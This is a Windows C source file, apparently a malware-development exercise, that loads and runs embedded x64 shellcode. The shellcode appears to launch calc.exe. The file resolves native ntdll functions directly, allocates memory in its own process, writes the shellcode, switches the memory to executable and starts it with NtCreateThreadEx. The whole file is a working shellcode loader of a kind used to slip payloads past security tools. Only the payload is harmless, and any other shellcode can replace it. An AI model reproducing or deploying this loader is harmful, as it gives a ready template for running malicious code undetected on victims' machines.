#include <stdio.h>
#include <Windows.h>
#include <stdlib.h>

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif

#define STATUS_SUCCESS ((NTSTATUS)0x00000000L)

// Manually define native API types (Windows.h does not include them by default)
typedef struct _UNICODE_STRING {
    USHORT Length;
    USHORT MaximumLength;
    PWCH   Buffer;
} UNICODE_STRING, * PUNICODE_STRING;

typedef struct _OBJECT_ATTRIBUTES {
    ULONG Length;
    HANDLE RootDirectory;
    PUNICODE_STRING ObjectName;
    ULONG Attributes;
    PVOID SecurityDescriptor;
    PVOID SecurityQualityOfService;
} OBJECT_ATTRIBUTES, * POBJECT_ATTRIBUTES;

typedef const OBJECT_ATTRIBUTES* PCOBJECT_ATTRIBUTES;

typedef struct _CLIENT_ID {
    HANDLE UniqueProcess;
    HANDLE UniqueThread;
} CLIENT_ID, * PCLIENT_ID;

// Manually define the NtOpenProcess function pointer type (with different name to avoid conflict)
typedef NTSTATUS(NTAPI* fnOpenProcess)(
    _Out_ PHANDLE ProcessHandle,
    _In_ ACCESS_MASK DesiredAccess,
    _In_ PCOBJECT_ATTRIBUTES ObjectAttributes,
    _In_opt_ PCLIENT_ID ClientId
    );

typedef NTSTATUS (NTAPI* fnNtWriteVirtualMemory)(
    IN HANDLE ProcessHandle,
    IN PVOID BaseAddress,
    IN PVOID Buffer,
    IN SIZE_T NumberOfBytesToWrite,
    OUT PSIZE_T NumberOfBytesWritten OPTIONAL);

typedef NTSTATUS (NTAPI* fnNtAllocateVirtualMemory)(
    IN HANDLE ProcessHandle,
    IN OUT PVOID* BaseAddress,
    IN ULONG ZeroBits,
    IN OUT PSIZE_T RegionSize,
    IN ULONG AllocationType,
    IN ULONG Protect);

typedef NTSTATUS (NTAPI* fnNtProtectVirtualMemory)(
    IN HANDLE ProcessHandle,
    IN OUT PVOID* BaseAddress,
    IN OUT PSIZE_T RegionSize,
    IN ULONG NewProtect,
    OUT PULONG OldProtect);

typedef struct _PS_ATTRIBUTE
{
    ULONG  Attribute;
    SIZE_T Size;
    union
    {
        ULONG Value;
        PVOID ValuePtr;
    } u1;
    PSIZE_T ReturnLength;
} PS_ATTRIBUTE, * PPS_ATTRIBUTE;
typedef struct _PS_ATTRIBUTE_LIST
{
    SIZE_T       TotalLength;
    PS_ATTRIBUTE Attributes[1];
} PS_ATTRIBUTE_LIST, * PPS_ATTRIBUTE_LIST;

typedef NTSTATUS(NTAPI* fnNtCreateThreadEx)(
    OUT PHANDLE ThreadHandle,
    IN ACCESS_MASK DesiredAccess,
    IN POBJECT_ATTRIBUTES ObjectAttributes OPTIONAL,
    IN HANDLE ProcessHandle,
    IN PVOID StartRoutine,
    IN PVOID Argument OPTIONAL,
    IN ULONG CreateFlags,
    IN SIZE_T ZeroBits,
    IN SIZE_T StackSize,
    IN SIZE_T MaximumStackSize,
    IN PPS_ATTRIBUTE_LIST AttributeList OPTIONAL);


int main(int argc, char* argv[]) {
    
    printf("Press Enter to Continue \n");
    getchar();
    unsigned char buf[] =
        "\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50"
        "\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52"
        "\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a"
        "\x4d\x31\xc9\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41"
        "\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52"
        "\x20\x8b\x42\x3c\x48\x01\xd0\x8b\x80\x88\x00\x00\x00\x48"
        "\x85\xc0\x74\x67\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b\x40"
        "\x20\x49\x01\xd0\xe3\x56\x48\xff\xc9\x41\x8b\x34\x88\x48"
        "\x01\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41"
        "\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39\xd1"
        "\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c"
        "\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48\x01"
        "\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41\x5a"
        "\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b"
        "\x12\xe9\x57\xff\xff\xff\x5d\x48\xba\x01\x00\x00\x00\x00"
        "\x00\x00\x00\x48\x8d\x8d\x01\x01\x00\x00\x41\xba\x31\x8b"
        "\x6f\x87\xff\xd5\xbb\xcd\x64\x9f\x68\x41\xba\xa6\x95\xbd"
        "\x9d\xff\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0"
        "\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff"
        "\xd5\x63\x61\x6c\x63\x2e\x65\x78\x65\x00";

    PBYTE  pShellcode = (PBYTE)buf;
    SIZE_T sShellcode = sizeof(buf);
    SIZE_T sNumberOfBytesWritten = 0;
    HANDLE hProcess = NULL;
    NTSTATUS STATUS = 0;

    HMODULE hModule = GetModuleHandleA("ntdll.dll");
    if (!hModule) {
        printf("GetModuleHandleA failed: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }

    fnOpenProcess pNtOpenProcess = (fnOpenProcess)GetProcAddress(hModule, "NtOpenProcess");
    fnNtAllocateVirtualMemory pNtAllocateVirtualMemory = (fnNtAllocateVirtualMemory)GetProcAddress(hModule, "NtAllocateVirtualMemory");
    fnNtProtectVirtualMemory pNtProtectVirtualMemory = (fnNtProtectVirtualMemory)GetProcAddress(hModule, "NtProtectVirtualMemory");
    fnNtWriteVirtualMemory pNtWriteVirtualMemory = (fnNtWriteVirtualMemory)GetProcAddress(hModule, "NtWriteVirtualMemory");
    fnNtCreateThreadEx pNtCreateThreadEx = (fnNtCreateThreadEx)GetProcAddress(hModule, "NtCreateThreadEx");
    
    if (!pNtOpenProcess) {
        printf("GetProcAddress failed: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }

    hProcess = GetCurrentProcess();
    PVOID buffer = NULL;
    SIZE_T bufferSize = 1000;
    PULONG NumOfByteWritten;
    PULONG OLDPROC = 0;
    
    pNtAllocateVirtualMemory(hProcess, (PVOID*)&buffer, (ULONG_PTR)0, &bufferSize, (ULONG_PTR)MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    printf("Memory allocated RW at 0x%p \n", buffer);

    pNtWriteVirtualMemory(hProcess, buffer, buf, sShellcode, &NumOfByteWritten);
    printf("Wrote to memory \n");

    pNtProtectVirtualMemory(hProcess, &buffer, &sShellcode, PAGE_EXECUTE_READ, &OLDPROC);
    printf("Protections flipped RX \n");

    HANDLE hThread;
    pNtCreateThreadEx(&hThread, GENERIC_WRITE, NULL, hProcess, (LPTHREAD_START_ROUTINE)buffer, NULL, FALSE, 0, 0, 0, NULL);
    getchar();

    CloseHandle(hThread);
    CloseHandle(hProcess);
    return EXIT_SUCCESS;
}